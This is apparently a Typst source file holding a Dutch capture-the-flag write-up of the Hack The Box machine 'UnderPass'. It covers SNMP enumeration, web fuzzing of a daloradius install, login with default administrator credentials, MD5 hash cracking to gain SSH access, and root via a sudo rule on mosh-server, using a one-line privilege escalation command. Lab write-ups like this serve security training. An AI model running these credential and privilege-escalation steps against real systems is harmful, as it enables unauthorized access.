#import "/template.typ": article
#document(
  "/writeups/underpass.html",
  title: "UnderPass",
  date: datetime(year: 2025, month: 1, day: 23),
  keywords: ("linux", "easy"),
)[
  #show: article

  Eerste nmap scan toont niks spannends en er draait wel een http server maar
  dat is puur de standaard apache2 pagina.

  Via een UDP scan lijkt er wel een poort 161 (snmp) te draaien.

  ```
  Not shown: 60 closed udp ports (port-unreach), 39 open|filtered udp ports (no-response)
  PORT    STATE SERVICE VERSION
  161/udp open  snmp    SNMPv1 server (public)
  Service Info: Host: UnDerPass.htb is the only daloradius server in the basin!
  ```

  Met `snmpwalk` en de `public` string krijg ik een set gegevens terug waaronder
  een user, `steve@underpass.htb`. Daarnaast komt er ook een `daloradius` tekst
  terug, dit lijkt ook een folder op de http server zelf te zijn.

  Wanneer ik op deze folder een fuzz actie doe kom ik wel een paar dingen tegen:

  ```
   :: Method           : GET
   :: URL              : http://underpass.htb/daloradius/app/FUZZ
  ________________________________________________
  .hta                    [Status: 403, Size: 278, Words: 20, Lines: 10]
  .htaccess               [Status: 403, Size: 278, Words: 20, Lines: 10]
  .htpasswd               [Status: 403, Size: 278, Words: 20, Lines: 10]
  common                  [Status: 301, Size: 330, Words: 20, Lines: 10]
  users                   [Status: 301, Size: 329, Words: 20, Lines: 10]
  ```

  Verder fuzzen en ik vind de volgende pagina's:

  - http://underpass.htb/daloradius/app/operators/login.php
  - http://underpass.htb/daloradius/app/users/login.php

  Bij de `operators` kunnen we inloggen met de standaard credentials voor
  daloradius `administrator:radius`. In het dashboard is ook een users overzicht
  waar een user staat met daarbij een MD5 hash voor het wachtwoord. Dit is
  relatief makelijk te kraken en hiermee krijg ik de credentials
  `svcMosh:underwaterfriends`.

  Deze credentials werken ook voor SSH.

  = PrivEsc

  Met `sudo -l` is te zien dat zonder wachtwoord `/usr/bin/mosh-server` gedraaid
  mag worden. Hier zit ook een `--server` parameter in om aan te geven met welke
  server er verbonden moet worden. Deze twee zijn te combineren in 1 command:

  ```bash
  mosh --server="sudo /usr/bin/mosh-server" localhost
  ```

  Hiermee verbind ik met een `mosh-server` die als root draait op de eigen host
  en nu ben ik root.
]
